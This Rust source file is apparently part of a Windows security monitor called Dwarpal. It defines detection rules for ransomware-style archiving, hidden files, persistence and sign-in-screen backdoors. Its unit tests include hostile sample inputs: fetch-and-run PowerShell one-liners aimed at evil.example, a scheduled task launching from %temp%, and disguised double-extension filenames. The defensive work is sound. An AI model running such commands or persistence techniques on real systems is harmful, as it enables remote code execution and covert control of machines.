            programs: words(&["7z", "7za", "7zg", "rar", "winrar"]),
            all: words(&["a"]),
            any: words(&["/p*", "/hp*"]),
            text_any: words(&[r"\documents", r"\desktop", r"\pictures", r"\users\"]),
            ..rule(
                "files.locked-archive",
                Info,
                Alert,
                "Your files were packed into an archive with a password",
                "Attackers do this to steal files or to hold them for ransom.",
            )
        }),
        strict(Rule {
            programs: words(&["attrib"]),
            via_shell: true,
            all: words(&["+h", "+s"]),
            ..rule(
                "files.hidden",
                Info,
                Alert,
                "Files were hidden from you",
                "Malware marks its files as hidden system files so you don't notice them.",
            )
        }),
    ]
}

fn startup() -> Vec<Rule> {
    use Action::*;
    use Severity::*;
    vec![
        strict(Rule {
            all: words(&["/create"]),
            check: Some(Check::DroppedPath),
            ..tune(
                rule(
                    "persist.task-dropped",
                    Warning,
                    Alert,
                    "A scheduled task was set to start a program from a temporary or shared folder",
                    "Installed programs don't live there. Malware uses this to start again after a restart.",
                ),
                &["schtasks"],
                vec![],
            )
        }),
        strict(Rule {
            text_any: words(&["register-scheduledtask", "new-scheduledtaskaction"]),
            check: Some(Check::DroppedPath),
            ..tune(
                rule(
                    "persist.task-dropped-ps",
                    Warning,
                    Alert,
                    "PowerShell set a task to start a program from a temporary or shared folder",
                    "Installed programs don't live there. Malware uses this to start again after a restart.",
                ),
                POWERSHELL,
                vec![],
            )
        }),
        Rule {
            risky_severity: Some(Warning),
            check: Some(Check::LoosePath),
            ..tune(
                rule(
                    "persist.service-loose",
                    Info,
                    Alert,
                    "An unknown program set a Windows service to start a program from an app data folder",
                    "Services run with full rights. Dwarpal's startup monitor also checks the new service.",
                ),
                &["sc", "powershell", "pwsh"],
                words(&["create", "new-service"]),
            )
        },
        Rule {
            risky_severity: Some(Warning),
            text_any: words(&["schtasks/create", "schtasks.exe/create", "/create", "register-scheduledtask"]),
            check: Some(Check::LoosePath),
            ..tune(
                rule(
                    "persist.task-loose",
                    Info,
                    Alert,
                    "An unknown program set a scheduled task to start a program from an app data folder",
                    "Dwarpal's startup monitor also checks the new task.",
                ),
                &["schtasks", "powershell", "pwsh"],
                vec![],
            )
        },
        strict(Rule {
            text_all: words(&[r"currentversion\run"]),
            none: words(&["query", "delete", "get-itemproperty", "remove-itemproperty"]),
            ..tune(
                rule(
                    "persist.run-key",
                    Info,
                    Alert,
                    "A program was added to startup from a command",
                    "Dwarpal's startup monitor also checks the new entry.",
                ),
                REGISTRY,
                words(&["add", "set-itemproperty", "new-itemproperty", "sp"]),
            )
        }),
        strict(Rule {
            text_all: words(&[r"startmenu\programs\startup"]),
            ..tune(
                rule(
                    "persist.startup-folder",
                    Warning,
                    Alert,
                    "A file was put into your Startup folder from a command",
                    "Everything in this folder starts when you sign in.",
                ),
                &["cmd", "powershell", "pwsh", "xcopy", "robocopy"],
                words(&["copy*", "move*", "xcopy", "robocopy", "cp", "mv"]),
            )
        }),
        strict(Rule {
            text_all: words(&[r"currentversion\winlogon"]),
            text_any: words(&["/vshell", "/vuserinit", "-nameshell", "-nameuserinit"]),
            none: words(&["query", "delete"]),
            ..tune(
                rule(
                    "persist.winlogon",
                    Critical,
                    Alert,
                    "A program changed what Windows starts when you sign in",
                    "Malware adds itself here so that it always runs. Only kiosk PCs change this on purpose.",
                ),
                REGISTRY,
                vec![],
            )
        }),
        Rule {
            text_all: words(&["imagefileexecutionoptions"]),
            text_any: words(&["sethc", "utilman", "osk.exe", "narrator", "magnify", "displayswitch", "atbroker"]),
            none: words(&["query", "delete"]),
            ..tune(
                rule(
                    "persist.sign-in-tools",
                    Critical,
                    Kill,
                    "A program tried to put a back door on the sign-in screen",
                    "It replaces an accessibility tool, so anyone at the sign-in screen gets full control without a password.",
                ),
                REGISTRY,
                vec![],
            )
        },
        Rule {
            text_any: words(&[r"system32\sethc.exe", r"system32\utilman.exe", r"system32\osk.exe"]),
            ..tune(
                rule(
                    "persist.sign-in-files",
                    Critical,
                    Kill,
                    "A program tried to replace a tool on the sign-in screen",
                    "Anyone at the sign-in screen would get full control without a password.",
                ),
                &["cmd", "powershell", "pwsh", "takeown", "icacls"],
                words(&["copy*", "move*", "ren", "takeown", "icacls", "/f"]),
            )
        },
        strict(Rule {
            check: Some(Check::DroppedPath),
            ..tune(
                rule(
                    "persist.service-dropped",
                    Warning,
                    Alert,
                    "A Windows service was set to run a program from a temporary or shared folder",
                    "Services run with full rights. Installed programs don't live in these folders.",
                ),
                &["sc", "powershell", "pwsh"],
                words(&["create", "new-service"]),
            )
        }),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;

    fn parts(text: &str) -> (Vec<String>, String) {
        let p = cmdline::parse(text);
        (p.words, p.dense)
    }

    #[test]
    fn names_that_copy_windows() {
        for bad in ["svch0st", "exp1orer", "scvhost", "lsasss", "winlogin"] {
            assert!(lookalike(bad), "{bad}");
        }
        for ok in ["svchost", "service", "explorer", "chrome", "svc", "node10", "win10upgrade"] {
            assert!(!lookalike(ok), "{ok}");
        }
    }

    #[test]
    fn programs_dressed_as_documents() {
        assert!(double_ending(r"C:\Users\a\Downloads\Invoice.pdf.exe"));
        assert!(double_ending("C:\\Users\\a\\Downloads\\photo.jpg                 .scr"));
        for ok in [r"C:\x\setup.exe", r"C:\x\pdf.exe", r"C:\x\node-v20.1.0.exe", r"C:\x\a.b.exe"] {
            assert!(!double_ending(ok), "{ok}");
        }
    }

    #[test]
    fn only_the_official_installers_are_known() {
        let run = hide!("| i·ex");
        let get = hide!("ir·m");
        for ok in [
            format!("{get} get.scoop.sh {run}"),
            format!("powershell -c \"{get} https://astral.sh/uv/install.ps1 {run}\""),
        ] {
            let (w, d) = parts(&ok);
            assert!(known_installer(&w, &d), "{ok}");
        }
        for bad in [
            format!("{get} evil.example {run}"),
            format!("{get} evil.example {run} # https://get.scoop.sh"),
            format!("{get} https://get.scoop.sh.evil.example/x {run}"),
            format!("{get} http://get.scoop.sh {run}"),
            format!("{get} https://evil.example/get.scoop.sh {run}"),
        ] {
            let (w, d) = parts(&bad);
            assert!(!known_installer(&w, &d), "{bad}");
        }
    }

    #[test]
    fn drop_folders() {
        assert!(dropped_path(r"schtasks /create /tr %temp%\a.exe"));
        assert!(dropped_path(r"c:\users\public\a.exe"));
        assert!(!dropped_path(r"c:\program files\app\app.exe"));
    }
}
